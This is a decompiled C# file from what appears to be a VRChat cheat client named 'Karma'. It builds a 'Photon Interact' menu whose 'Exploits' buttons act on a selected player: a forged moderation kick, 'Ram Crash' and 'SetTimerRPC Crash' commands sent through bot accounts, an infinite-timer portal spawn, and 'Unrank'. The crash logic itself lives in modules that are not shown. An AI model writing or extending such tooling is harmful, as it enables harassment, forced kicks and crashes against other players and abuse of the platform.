using System;
using Karma.Api;
using Karma.Exploits;
using Karma.Extensions;
using Karma.Modules;
using UnityEngine;

namespace Karma.Menus;

internal class PhotonInteract
{
	public static MenuPage Page;

	public static void Initialize()
	{
		Page = new MenuPage("Photon Interact");
		Page.AddCategory("Main").AddSingleButton("Set Target", () =>
		{
			QuickMenuUtils.GetSelectedPlayer().SetBotTarget();
			PhotonBots.Send($"SetTarget>{QuickMenuUtils.GetSelectedPlayer().field_Private_VRCPlayerApi_0.playerId}");
			PhotonBots.TargetID = QuickMenuUtils.GetSelectedPlayer().field_Private_VRCPlayerApi_0.playerId;
			PhotonBots.Target = QuickMenuUtils.GetSelectedVRCPlayer();
		}, "");
		ButtonCategory buttonCategory = Page.AddCategory("Exploits");
		buttonCategory.AddSingleButton("Force Kick", () =>
		{
			Karma.Exploits.Exploits.SendModerationEvent(QuickMenuUtils.GetSelectedPlayer().GetUserId());
		}, "Force Kick");
		buttonCategory.AddSingleButton("Ram Crash", () =>
		{
			PhotonBots.Send("TCrash>" + QuickMenuUtils.GetSelectedPlayer().GetUserId() + "/" + WorldUtils.GetInstanceId());
		}, "Ram Crash");
		buttonCategory.AddSingleButton("SetTimerRPC\nCrash", () =>
		{
			//IL_0047: Unknown result type (might be due to invalid IL or missing references)
			//IL_004c: Unknown result type (might be due to invalid IL or missing references)
			PhotonBots.Send("TargetTimerRPCCrash>" + QuickMenuUtils.GetSelectedPlayer().GetUserId());
			WorldUtils.SpawnPortal("wrld_5b89c79e-c340-4510-be1b-476e9fcdedcc", Global.RandomDigitsUnseeded(5), new Random().Next(int.MinValue, int.MaxValue), new Vector3(99f, 99f, 99f), Quaternion.identity).SetPortalTimer(float.PositiveInfinity);
		}, "Portal clap");
		buttonCategory.AddSingleButton("Friend", () =>
		{
			PhotonBots.Send("Friend>" + QuickMenuUtils.GetSelectedPlayer().GetUserId());
		}, "");
		buttonCategory.AddSingleButton("Unrank", () =>
		{
			PhotonBots.Send("Unrank>" + QuickMenuUtils.GetSelectedPlayer().GetUserId());
		}, "");
		Page.AddCategory("Discord");
	}
}
